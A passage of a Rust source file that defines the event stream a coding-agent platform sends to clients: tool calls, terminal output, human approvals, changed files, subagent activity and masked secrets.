//! The normalized event stream of a coding-agent turn (TECH-2026-019 §7, §10).
//!
//! Every event the turn reports — reply text, a thought, a plan, a tool call, an approval, a
//! mode change, the agent's commands, a warning, an error — is one [`Event`]: a fixed envelope (`schema_version`,
//! `event`, `seq`, `ts`, `session_id`, `turn_id`) around one [`EventBody`]. [`sse`](super::sse)
//! sends each as an A2A `working` frame tagged `metadata.kind = event`, so a client reads one
//! shape whichever agent ran the turn.
//!
//! A tool call is reported many times as it runs. [`EventStream`] keeps one record per
//! `tool_id`: the first event for an id carries everything known, each later one only what
//! changed, and a client merges them by `tool_id`.
//!
//! A subagent's activity (ACP `subagents`, see [`subagents`](super::subagents)) is reported as the
//! turn's own is, every event of it tagged `subagent` with the subagent's session id, and its tool
//! calls keyed `<subagent>:<call id>` so no two sessions' calls share a `tool_id`. What is known of
//! each subagent goes out as a `subagent` event.

use std::collections::HashMap;

use agent_client_protocol::v1::schema::{
    ContentBlock, ContentChunk, EmbeddedResourceResource, Plan, PlanEntryPriority, PlanEntryStatus,
    SessionUpdate, ToolCall, ToolCallContent, ToolCallLocation, ToolCallStatus, ToolCallUpdate,
    ToolKind,
};
use chrono::{DateTime, Utc};
use nasiko_acp_client::{SKILL_KIND, skill_loaded};
use serde::Serialize;
use uuid::Uuid;

use super::args::{
    self, AcpDiff, ArgsView, CallInput, DeclaredChange, DiffView, FileDiff, FileRead, McpInfo, Risk,
};
use super::commands::SessionCommand;
use super::files::{GIT_DIFF_PATH_LIMIT, GitDiff};
use super::mcp_facts::{McpCall, ToolFacts, ToolLookup};
use super::modes::scope::WorkspaceRoots;
use super::subagents::{Asker, KnownSubagent, SubagentEvent, SubagentLog, tool_key};

/// The contract's version. A client that sees a newer major version knows it may miss fields.
pub const SCHEMA_VERSION: &str = "1.0";

/// What the stream says when the list of changed files may not hold every changed file: git was
/// asked about more paths than it answers for, or its output was cut.
const CHANGES_MAY_BE_INCOMPLETE: &str = "The list of changed files may be incomplete: this call touched more files than \
     can be listed, or the diff was cut at the sandbox's size limit. Fetch the whole list from the session's diff route.";

/// The approval scopes Nasiko offers: this call only. Every answer reaches the agent as one
/// allow-once, so there is no standing scope for a client to pick.
const APPROVAL_SCOPES: [&str; 1] = ["once"];

/// One event of a turn's stream.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Event {
    pub schema_version: &'static str,
    /// Orders a turn's events; a client drops one it has already seen after a reconnect.
    pub seq: u64,
    pub ts: DateTime<Utc>,
    /// The frame's `contextId`, kept so a stored or exported event still says where it belongs.
    pub session_id: String,
    /// The frame's `taskId`.
    pub turn_id: String,
    /// The subagent whose activity this is (its session id); absent for the turn's own session.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub subagent: Option<String>,
    /// On a background phase's stream: a change to a tool call the turn that launched the phase
    /// left open (a Codex command left running), so that turn's call going on, never work of the
    /// agent's own cycle. Absent otherwise.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub turn_call: bool,
    #[serde(flatten)]
    pub body: EventBody,
}

/// What an [`Event`] reports. Serialized with its name as the `event` field.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(tag = "event", rename_all = "snake_case")]
pub enum EventBody {
    /// Reply text. `final` marks the closing answer: the text after the turn's last tool call.
    Message {
        text: String,
        #[serde(rename = "final", skip_serializing_if = "std::ops::Not::not")]
        is_final: bool,
    },
    Thought {
        text: String,
    },
    Plan {
        entries: Vec<PlanEntry>,
    },
    Tool(Box<ToolEvent>),
    Approval(ApprovalEvent),
    Mode(ModeEvent),
    /// The turn's changed files, as git sees them against `HEAD` after each edit; a client
    /// merges them by `path` into its "Changes" panel.
    Changes(ChangesEvent),
    /// The `/` commands the agent accepts now: its whole list, replacing any earlier one. Also
    /// kept on the session (`GET /api/sessions/{id}`'s `available_commands`).
    Commands {
        commands: Vec<SessionCommand>,
    },
    /// What is known of one of the turn's subagents; a client merges these by `id`.
    Subagent(Box<SubagentEvent>),
    /// What is known of one of the session's background tasks, sent whole whenever it changes; a
    /// client merges these by `id` (`coding::tasks`).
    Task(Box<super::tasks::KeptTask>),
    /// A person's message the agent took into the running turn, saved as `message_id`.
    Steered {
        message_id: Uuid,
        text: String,
    },
    /// A fact about the turn or the session (a call's own risks go in its `tool` event).
    Warning {
        code: String,
        message: String,
    },
    /// Why the turn failed; sent just before the A2A `failed` frame, which carries only text.
    Error {
        code: String,
        message: String,
        retryable: bool,
    },
}

impl EventBody {
    /// The event's name: its `event` field and the frame's `metadata.kind`.
    pub fn kind(&self) -> &'static str {
        match self {
            Self::Message { .. } => "message",
            Self::Thought { .. } => "thought",
            Self::Plan { .. } => "plan",
            Self::Tool(_) => "tool",
            Self::Approval(_) => "approval",
            Self::Mode(_) => "mode",
            Self::Changes(_) => "changes",
            Self::Commands { .. } => "commands",
            Self::Subagent(_) => "subagent",
            Self::Task(_) => "task",
            Self::Steered { .. } => "steered",
            Self::Warning { .. } => "warning",
            Self::Error { .. } => "error",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct PlanEntry {
    pub content: String,
    pub priority: PlanEntryPriority,
    pub status: PlanEntryStatus,
}

/// A tool call, or a change to one. Only `tool_id` is always present: a later event for the same
/// id carries only the fields that changed.
#[derive(Debug, Clone, Default, PartialEq, Serialize)]
pub struct ToolEvent {
    pub tool_id: String,
    /// Nasiko's kind for the call; normally the agent's ACP kind.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub tool_kind: Option<String>,
    /// The tool's own name (ACP `ToolCall.name`), when the agent sends one.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub tool_name: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub title: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub locations: Option<Vec<Location>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub source: Option<ToolSource>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub status: Option<ToolStatus>,
    /// What the call will do, as one view ([`args`]); sent again only when it changes.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub args: Option<ArgsView>,
    /// How risky the call is. Judged from what the call asks for, whole, not from `args`, which is
    /// cut for display; sent with every new `args`, and alone when only the risk changed.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub risk: Option<Risk>,
    /// For a call to an MCP gateway tool whose server Nasiko found: the standing facts a client
    /// draws beside `risk` (the class the call is held to, the network badge). Sent when they are
    /// first known, and again only if they change.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub mcp: Option<McpInfo>,
    /// Who decided the call could run, and whether Nasiko could actually stop it.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub authorization: Option<Authorization>,
    /// The call hands work to another agent, as OpenCode's `task` tool does (its subagents are
    /// not ACP sessions): what for, and to which agent. Sent when first known, and again only if it
    /// changes.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub delegation: Option<Delegation>,
    /// What the call produced, from the agent's ACP content.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub blocks: Option<Vec<Block>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub error: Option<ToolError>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub started_at: Option<DateTime<Utc>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub ended_at: Option<DateTime<Utc>>,
}

/// A tool call that delegates to another agent: its short description and the agent's type.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Delegation {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub agent: String,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Location {
    pub path: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub line: Option<u32>,
}

/// Where a tool call came from: the agent, and its own ACP kind when that differs from
/// `tool_kind` (an MCP call Nasiko classified, say).
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ToolSource {
    pub agent: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub acp_kind: Option<String>,
}

impl ToolSource {
    /// `acp_kind` is kept only when it says something `tool_kind` doesn't.
    pub fn new(agent: &str, acp_kind: &str, tool_kind: &str) -> Self {
        Self {
            agent: agent.to_owned(),
            acp_kind: (acp_kind != tool_kind).then(|| acp_kind.to_owned()),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ToolStatus {
    Pending,
    AwaitingApproval,
    /// Answered yes; the agent hasn't started it yet.
    Approved,
    InProgress,
    Completed,
    Failed,
    Rejected,
    Expired,
    Canceled,
}

impl ToolStatus {
    fn from_acp(status: ToolCallStatus) -> Self {
        match status {
            ToolCallStatus::Pending => Self::Pending,
            ToolCallStatus::InProgress => Self::InProgress,
            ToolCallStatus::Completed => Self::Completed,
            ToolCallStatus::Failed => Self::Failed,
            // A status added to ACP after this was written: treat it as still running.
            _ => Self::InProgress,
        }
    }

    fn is_terminal(self) -> bool {
        matches!(
            self,
            Self::Completed | Self::Failed | Self::Rejected | Self::Expired | Self::Canceled
        )
    }
}

/// One piece of what a call produced.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum Block {
    Text {
        text: String,
    },
    Resource {
        #[serde(skip_serializing_if = "Option::is_none")]
        uri: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        name: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        mime: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        text: Option<String>,
    },
    /// The change as applied, sent only when it differs from the proposal in `args`.
    Diff {
        files: Vec<FileDiff>,
    },
    /// A terminal the agent embedded: its command, and its output and exit status once Nasiko
    /// knows them (it ran the command, or the agent streamed it). A later `tool` event may carry
    /// the same terminal again; it replaces the block with the same `terminal_id`.
    Terminal(TerminalBlock),
    /// The call's raw output, sent only when nothing else shows what it returned; or, with no
    /// output, why no diff could be shown.
    Raw {
        #[serde(skip_serializing_if = "Option::is_none")]
        output: Option<serde_json::Value>,
        #[serde(skip_serializing_if = "Option::is_none")]
        note: Option<String>,
    },
}

/// A command's block (TECH-2026-019 §7 `terminal`).
#[derive(Debug, Clone, Default, PartialEq, Serialize)]
pub struct TerminalBlock {
    pub terminal_id: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    /// One stream, in the order written.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub output: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub exit_code: Option<i32>,
    /// The signal that stopped it; a killed process has no exit code.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub signal: Option<String>,
    /// `output` lost its beginning.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub truncated: Option<bool>,
    /// The 1-based lines of `output` that came from stderr, when the source could tell.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub stderr_lines: Vec<usize>,
}

/// Most output a terminal block carries, in bytes; the rest is cut from the front.
const TERMINAL_CAP: usize = 64 * 1024;

impl TerminalBlock {
    pub fn new(terminal_id: impl Into<String>) -> Self {
        Self {
            terminal_id: terminal_id.into(),
            ..Self::default()
        }
    }

    /// Take what `newer` knows over what this block knew.
    fn merge(&mut self, newer: &TerminalBlock) {
        fn over<T: Clone>(old: &mut Option<T>, new: &Option<T>) {
            if new.is_some() {
                old.clone_from(new);
            }
        }
        over(&mut self.command, &newer.command);
        over(&mut self.cwd, &newer.cwd);
        over(&mut self.exit_code, &newer.exit_code);
        over(&mut self.signal, &newer.signal);
        if newer.output.is_some() {
            self.output.clone_from(&newer.output);
            self.stderr_lines.clone_from(&newer.stderr_lines);
            self.truncated = newer.truncated;
        }
        self.cap();
    }

    /// Output streamed in pieces (Codex's `_meta.terminal_output`).
    fn append(&mut self, data: &str) {
        self.output.get_or_insert_with(String::new).push_str(data);
        self.cap();
    }

    fn cap(&mut self) {
        let Some(output) = self.output.as_mut() else {
            return;
        };
        if output.len() <= TERMINAL_CAP {
            return;
        }
        // Mask before cutting: a secret the cut runs through must not leave a readable half.
        *output = args::mask_text(output);
        if output.len() <= TERMINAL_CAP {
            return;
        }
        let mut cut = output.len() - TERMINAL_CAP;
        while !output.is_char_boundary(cut) {
            cut += 1;
        }
        let dropped_lines = output[..cut].matches('\n').count();
        output.drain(..cut);
        self.truncated = Some(true);
        self.stderr_lines = self
            .stderr_lines
            .iter()
            .filter_map(|line| line.checked_sub(dropped_lines).filter(|l| *l > 0))
            .collect();
    }
}

/// Who decided a tool call could run, and whether Nasiko could stop it had the answer been no
/// (`enforced`): true only where Nasiko does the work itself, as for files and commands an agent
/// asks it to handle.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Authorization {
    /// `allow` or `deny`.
    pub decision: &'static str,
    /// The session's mode the decision followed.
    pub mode: String,
    /// `mode_gate`.
    pub decided_by: &'static str,
    pub enforced: bool,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ToolError {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub code: Option<String>,
    pub message: String,
}

/// A request for a human's answer about a tool call. It points at the `tool` event by
/// `tool_id` rather than copying it.
#[derive(Debug, Clone, Default, PartialEq, Serialize)]
pub struct ApprovalEvent {
    pub hitl_id: Uuid,
    pub tool_id: String,
    pub status: ApprovalStatus,
    /// The agent's options, without `allow_always` / `reject_always`: Nasiko answers the agent
    /// once per call, so every call keeps passing through it.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub options: Option<Vec<ApprovalOption>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub scopes: Option<Vec<&'static str>>,
    /// When the wait ends without an answer: the turn's deadline.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub expires_at: Option<DateTime<Utc>>,
    /// On a settled approval: `allow` or `reject`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub chosen: Option<&'static str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub scope: Option<String>,
    /// The human's note on a reject.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    /// What changed between the preview and this approval, so the card can say so.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub warnings: Option<Vec<ApprovalWarning>>,
    /// The subagent whose tool call this is, when a subagent asked.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub asked_by: Option<Asker>,
}

/// A fact about an approval the human should see before answering.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ApprovalWarning {
    pub code: &'static str,
    pub message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
}

impl ApprovalWarning {
    /// `path` no longer holds what the call's diff was made from. On the pending card.
    pub fn changed_since_preview(path: &str) -> Self {
        Self {
            code: "file_changed_since_preview",
            message: format!(
                "{} changed after this diff was made. Check the file before approving.",
                file_name(path)
            ),
            path: Some(path.to_owned()),
        }
    }

    /// `path` changed after the card was shown, so the approval was not applied. On the settled
    /// approval, which was answered no.
    pub fn approval_not_applied(path: &str) -> Self {
        Self {
            code: "approval_not_applied",
            message: format!(
                "{} changed after this diff was shown, so your approval was not applied and the agent was told no. Ask it to make the change again to see the new diff.",
                file_name(path)
            ),
            path: Some(path.to_owned()),
        }
    }
}

fn file_name(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

/// What changed in the "Changes" panel: `files` replace the entries with the same `path` (or are
/// new), and the files in `removed` no longer differ from `HEAD`.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ChangesEvent {
    pub files: Vec<FileDiff>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub removed: Vec<String>,
    /// Where `files` came from.
    pub source: ChangeSource,
}

/// Where a `changes` event's files came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ChangeSource {
    /// Git's diff of the workspace against `HEAD`.
    Git,
    /// The call's own diff, as the agent sent it: the workspace is no git repository, so this is
    /// what the call says it changed, not what the files now hold against a commit.
    Agent,
}

/// Something the stream wants read from the session's workspace before it can say more about a
/// tool call. [`sse`](super::sse) does the reading and hands the answer back.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum FileWork {
    /// Read these files to make the call's diff exact ([`EventStream::upgraded`]).
    Read { tool_id: String, paths: Vec<String> },
    /// Read these files, the ones an approval's diff is about, now that its card is shown
    /// ([`EventStream::approval_checked`]).
    Check {
        tool_id: String,
        hitl_id: Uuid,
        paths: Vec<String>,
    },
    /// Take git's diff of these paths against `HEAD`: an edit finished
    /// ([`EventStream::git_diffed`]).
    GitDiff { tool_id: String, paths: Vec<String> },
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ApprovalStatus {
    #[default]
    Pending,
    Approved,
    Rejected,
    Expired,
    Canceled,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ApprovalOption {
    pub id: String,
    pub name: String,
    pub kind: String,
}

/// A change of the session's mode. Defined here; sent by the mode gate.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ModeEvent {
    /// The Nasiko mode, or `None` when the agent is in one of its own modes.
    pub canonical: Option<String>,
    pub agent_mode_id: Option<String>,
    /// `user` or `agent`.
    pub by: String,
    pub previous: Option<String>,
    /// Why a different mode than the one asked for is in force.
    pub reason: Option<String>,
    /// `false` when the agent didn't apply the change.
    pub accepted: bool,
}

/// How a pending approval ended, as the permission delegate saw it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ApprovalSettled {
    pub hitl_id: Uuid,
    pub tool_id: String,
    pub status: ApprovalStatus,
    pub scope: Option<String>,
    pub note: Option<String>,
    /// Why an approval the person gave was not applied: the files that changed under it.
    pub warnings: Vec<ApprovalWarning>,
}

/// What is known of a tool call so far, to tell what a later update changed.
#[derive(Debug, Default)]
struct ToolRecord {
    /// The kind last sent: Nasiko's, which is the agent's unless a parser reclassified the call.
    kind: Option<String>,
    /// What the agent said the kind is.
    acp_kind: Option<String>,
    name: Option<String>,
    title: Option<String>,
    status: Option<ToolStatus>,
    raw_input: Option<serde_json::Value>,
    meta: Option<serde_json::Value>,
    locations: Vec<Location>,
    /// The diffs the agent proposed before the call ran; they feed `args`.
    proposed: Vec<AcpDiff>,
    /// What the agent declared each proposed diff is, where it did (Codex's `_meta.kind`).
    declared: Vec<DeclaredChange>,
    sent_args: Option<ArgsView>,
    /// The risk last sent. Kept apart from `sent_args`: the view is cut, so two inputs that differ
    /// only past the cut render alike and may still be judged differently.
    sent_risk: Option<Risk>,
    sent_blocks: Vec<Block>,
    raw_output: Option<serde_json::Value>,
    /// Whether git's diff of the call has been asked for: once per call.
    git_asked: bool,
    authorization: Option<Authorization>,
    /// The MCP gateway tool the call is, once something in it has said so.
    mcp: Option<McpCall>,
    /// The MCP facts last sent.
    sent_mcp: Option<McpInfo>,
    /// The delegation last sent.
    sent_delegation: Option<Delegation>,
    /// The diffs the agent reported after the call started that differ from its proposal: the
    /// change as applied.
    applied: Vec<AcpDiff>,
    /// The subagent whose call this is (its session id); `None` for the turn's own.
    subagent: Option<String>,
}

/// Builds a turn's events in order, numbering them and keeping one record per tool call.
pub struct EventStream {
    session_id: String,
    turn_id: String,
    agent: String,
    /// The session's own directories, which a call's risk is judged against.
    roots: WorkspaceRoots,
    seq: u64,
    tools: HashMap<String, ToolRecord>,
    /// Reply text since the last tool call: the closing answer, if the turn ends now.
    tail: String,
    /// Reads waiting for [`Self::take_work`].
    work: Vec<FileWork>,
    /// MCP lookups waiting for [`Self::take_lookups`].
    lookups: Vec<ToolLookup>,
    /// The "Changes" panel: each file the turn's edits left differing from `HEAD`, by git's path.
    changes: std::collections::BTreeMap<String, FileDiff>,
    /// What is known of each terminal, whether or not a tool call shows it yet.
    terminals: HashMap<String, KnownTerminal>,
    /// Tool ids in the order they first appeared, newest last.
    order: Vec<String>,
    /// Approvals that have ended: a late check of their files has nothing left to warn.
    settled: std::collections::HashSet<Uuid>,
    /// What is known of the turn's subagents.
    subagents: SubagentLog,
    /// What is known of the session's background tasks.
    tasks: super::tasks::TaskLog,
}

/// What a stream that goes on from an earlier one starts from ([`EventStream::seeded`]): a
/// background phase's from the turn that launched it, so what it says of a subagent never resets
/// what the turn said, and a card the turn showed is still its subagent's when it settles.
#[derive(Debug, Clone, Default)]
pub struct StreamSeed {
    /// The subagents as the earlier stream knew them.
    pub subagents: Vec<KnownSubagent>,
    /// The subagent whose call each of these tool ids is (`subagents::tool_key`): the calls the
    /// questions carried over were asked for, which a subagent's known calls may not name.
    pub tool_owners: Vec<(String, String)>,
    /// The `seq` the task's stream got to before this one: its first event is numbered after it.
    /// `0` for a task's first stream.
    pub last_seq: u64,
    /// The background tasks as the earlier stream knew them.
    pub tasks: Vec<super::tasks::KeptTask>,
}

/// A terminal as far as the stream knows it.
#[derive(Debug, Clone, Default)]
struct KnownTerminal {
    block: TerminalBlock,
    authorization: Option<Authorization>,
}

impl EventStream {
    pub fn new(session_id: String, turn_id: String, agent: String) -> Self {
        Self {
            session_id,
            turn_id,
            agent,
            roots: WorkspaceRoots::default(),
            seq: 0,
            tools: HashMap::new(),
            tail: String::new(),
            work: Vec::new(),
            lookups: Vec::new(),
            changes: std::collections::BTreeMap::new(),
            terminals: HashMap::new(),
            order: Vec::new(),
            settled: std::collections::HashSet::new(),
            subagents: SubagentLog::default(),
            tasks: super::tasks::TaskLog::default(),
        }
    }

    /// Judge each call's risk against `roots`, the session's own directories.
    pub fn judged_within(mut self, roots: WorkspaceRoots) -> Self {
        self.roots = roots;
        self
    }

    /// What Nasiko learned of a terminal it runs for the agent: its command, output or exit, and
    /// the decision that let it run. Shown on the tool call that embeds the terminal, now or once
    /// one does.
    pub fn terminal(
        &mut self,
        block: TerminalBlock,
        authorization: Option<Authorization>,
    ) -> Option<Event> {
        let known = self
            .terminals
            .entry(block.terminal_id.clone())
            .or_insert_with(|| KnownTerminal {
                block: TerminalBlock::new(block.terminal_id.clone()),
                authorization: None,
            });
        known.block.merge(&block);
        if authorization.is_some() {
            known.authorization = authorization;
        }
        let known = known.clone();
        let tool_id = self
            .order
            .iter()
            .rev()
            .find(|id| {
                self.tools
                    .get(*id)
                    .is_some_and(|r| shows_terminal(r, &known.block.terminal_id))
            })?
            .clone();
        let record = self.tools.get_mut(&tool_id)?;
        let mut tool = ToolEvent::default_for(&tool_id);
        if let Some(block) = replace_terminal(record, &known.block) {
            tool.blocks = Some(vec![block]);
        }
        tool.authorization = changed_authorization(record, known.authorization);
        (tool != ToolEvent::default_for(&tool_id)).then(|| self.tool_event(tool))
    }

    /// Nasiko decided a write the agent asked it to make (ACP `fs/write_text_file`): the decision
    /// goes on the unfinished tool call that names the file, if one does.
    pub fn enforced(&mut self, path: &str, authorization: Authorization) -> Option<Event> {
        let tool_id = self
            .order
            .iter()
            .rev()
            .find(|id| {
                self.tools.get(*id).is_some_and(|r| {
                    !r.status.is_some_and(ToolStatus::is_terminal)
                        && touched(r).iter().any(|p| same_path(p, path))
                })
            })?
            .clone();
        let record = self.tools.get_mut(&tool_id)?;
        let mut tool = ToolEvent::default_for(&tool_id);
        tool.authorization = changed_authorization(record, Some(authorization));
        tool.authorization.is_some().then(|| self.tool_event(tool))
    }

    /// The stream going on from an earlier one that ended as `seed` says: its subagents known as
    /// they were, each of their calls theirs, its events numbered on.
    pub fn seeded(mut self, seed: StreamSeed) -> Self {
        self.seq = seed.last_seq;
        let calls = seed.subagents.iter().flat_map(|subagent| {
            subagent
                .tool_ids
                .iter()
                .map(|acp_id| (tool_key(Some(&subagent.id), acp_id), subagent.id.clone()))
        });
        let owned: Vec<(String, String)> = calls.chain(seed.tool_owners).collect();
        for (tool_id, subagent) in owned {
            self.own(tool_id, subagent);
        }
        self.subagents.seed(&seed.subagents);
        self.tasks = super::tasks::TaskLog::seeded(seed.tasks);
        self
    }

    /// Note that the call `tool_id` is `subagent`'s.
    fn own(&mut self, tool_id: String, subagent: String) {
        if !self.tools.contains_key(&tool_id) {
            self.order.push(tool_id.clone());
        }
        let record = self.tools.entry(tool_id).or_default();
        record.subagent.get_or_insert(subagent);
    }

    /// An event of the turn's own session.
    fn event(&mut self, body: EventBody) -> Event {
        self.event_in(None, body)
    }

    /// Every event leaves through here, so this is where secrets are masked: the stream's own
    /// records stay raw (see [`event_mask`](super::event_mask)). `subagent` tags the event with the
    /// subagent whose activity it is.
    fn event_in(&mut self, subagent: Option<String>, body: EventBody) -> Event {
        self.seq += 1;
        Event {
            schema_version: SCHEMA_VERSION,
            seq: self.seq,
            ts: Utc::now(),
            session_id: self.session_id.clone(),
            turn_id: self.turn_id.clone(),
            subagent,
            turn_call: false,
            body: super::event_mask::masked(body),
        }
    }

    pub fn message(&mut self, text: &str) -> Event {
        self.tail.push_str(text);
        self.event(EventBody::Message {
            text: text.to_owned(),
            is_final: false,
        })
    }

    /// The closing answer, when the turn ended with text after its last tool call.
    pub fn final_message(&mut self) -> Option<Event> {
        let text = std::mem::take(&mut self.tail);
        (!text.trim().is_empty()).then(|| {
            self.event(EventBody::Message {
                text,
                is_final: true,
            })
        })
    }

    pub fn thought(&mut self, text: &str) -> Event {
        self.event(EventBody::Thought {
            text: text.to_owned(),
        })
    }

    pub fn plan(&mut self, entries: Vec<PlanEntry>) -> Event {
        self.event(EventBody::Plan { entries })
    }

    /// The commands the agent accepts now.
    pub fn commands(&mut self, commands: Vec<SessionCommand>) -> Event {
        self.event(EventBody::Commands { commands })
    }

    /// A background task update, sent on the session of the subagent `parent` (`None`: the root):
    /// the task as it stands now, when this changed it.
    pub fn task(
        &mut self,
        parent: Option<&str>,
        update: &nasiko_acp_client::AsyncTaskUpdate,
    ) -> Option<Event> {
        let task = self.tasks.observe(parent, update, Utc::now())?;
        Some(self.event(EventBody::Task(Box::new(task))))
    }

    /// A background task the server knows whole (one a call left open stands for), when it is
    /// news to the stream.
    pub fn task_known(&mut self, task: super::tasks::KeptTask) -> Option<Event> {
        self.tasks
            .know(task.clone())
            .then(|| self.event(EventBody::Task(Box::new(task))))
    }

    /// A person's message the agent took into the turn.
    pub fn steered(&mut self, message_id: Uuid, text: String) -> Event {
        self.event(EventBody::Steered { message_id, text })
    }

    /// A fact about the turn itself, not about one call.
    pub fn warning(&mut self, code: &str, message: &str) -> Event {
        self.event(EventBody::Warning {
            code: code.to_owned(),
            message: message.to_owned(),
        })
    }

    pub fn error(&mut self, code: &str, message: &str, retryable: bool) -> Event {
        self.event(EventBody::Error {
            code: code.to_owned(),
            message: message.to_owned(),
            retryable,
        })
    }

    /// A tool call the agent announced. Sent whole; a repeat of a known id is treated as an
    /// update, so nothing already sent is sent again.
    pub fn tool_call(&mut self, call: &ToolCall) -> Event {
        self.tool_call_in(None, call)
    }

    /// A change to a tool call. `None` when it changes nothing a client shows.
    pub fn tool_update(&mut self, update: &ToolCallUpdate) -> Option<Event> {
        self.tool_update_in(None, update)
    }

    /// A change to a tool call the turn that launched this background phase left open, marked
    /// `turn_call`. `None` when it changes nothing a client shows.
    pub fn turn_call_update(&mut self, update: &ToolCallUpdate) -> Option<Event> {
        let mut event = self.tool_update_in(None, update)?;
        event.turn_call = true;
        Some(event)
    }

    /// What one of the turn's own updates says about its subagents: one announced or patched, a
    /// message to or from one, a call that names one.
    pub fn subagent_facts(&mut self, update: &SessionUpdate) -> Vec<Event> {
        self.subagent_events(None, update)
    }

    /// One update of the subagent `child`: its text, thoughts, plan and tool calls as the turn's
    /// own are reported, tagged with it (its text is never the turn's reply), then what the update
    /// says about the subagents.
    pub fn subagent_update(&mut self, child: &str, update: &SessionUpdate) -> Vec<Event> {
        let tag = Some(child.to_owned());
        let mut out = Vec::new();
        match update {
            SessionUpdate::AgentMessageChunk(chunk) => {
                if let Some(text) = chunk_text(chunk) {
                    let body = EventBody::Message {
                        text: text.to_owned(),
                        is_final: false,
                    };
                    out.push(self.event_in(tag, body));
                }
            }
            SessionUpdate::AgentThoughtChunk(chunk) => {
                if let Some(text) = chunk_text(chunk) {
                    let body = EventBody::Thought {
                        text: text.to_owned(),
                    };
                    out.push(self.event_in(tag, body));
                }
            }
            SessionUpdate::Plan(plan) => {
                let body = EventBody::Plan {
                    entries: plan_entries(plan),
                };
                out.push(self.event_in(tag, body));
            }
            SessionUpdate::ToolCall(call) => out.push(self.tool_call_in(Some(child), call)),
            SessionUpdate::ToolCallUpdate(change) => {
                out.extend(self.tool_update_in(Some(child), change));
            }
            _ => {}
        }
        out.extend(self.subagent_events(Some(child), update));
        out
    }

    /// The `subagent` events for what `update`, on `transcript`, changed of the turn's subagents.
    fn subagent_events(&mut self, transcript: Option<&str>, update: &SessionUpdate) -> Vec<Event> {
        let changes = self.subagents.observe(transcript, update, Utc::now());
        self.subagents
            .events(changes)
            .into_iter()
            .map(|subagent| self.event(EventBody::Subagent(Box::new(subagent))))
            .collect()
    }

    /// A tool call announced in `subagent`'s session, or the turn's own when `None`.
    fn tool_call_in(&mut self, subagent: Option<&str>, call: &ToolCall) -> Event {
        let fields = ToolFields {
            subagent,
            kind: Some(kind_name(&call.kind)),
            name: call.name.clone(),
            title: Some(call.title.clone()),
            locations: Some(&call.locations),
            status: Some(ToolStatus::from_acp(call.status)),
            raw_input: call.raw_input.clone(),
            meta: call.meta.clone().map(serde_json::Value::Object),
            content: Some(&call.content),
            raw_output: call.raw_output.clone(),
        };
        let tool = self.apply(tool_key(subagent, &call.tool_call_id.0), fields);
        self.tool_event(tool)
    }

    /// A change to a tool call in `subagent`'s session, or the turn's own when `None`.
    fn tool_update_in(&mut self, subagent: Option<&str>, update: &ToolCallUpdate) -> Option<Event> {
        let f = &update.fields;
        let fields = ToolFields {
            subagent,
            kind: f.kind.as_ref().map(kind_name),
            name: f.name.clone(),
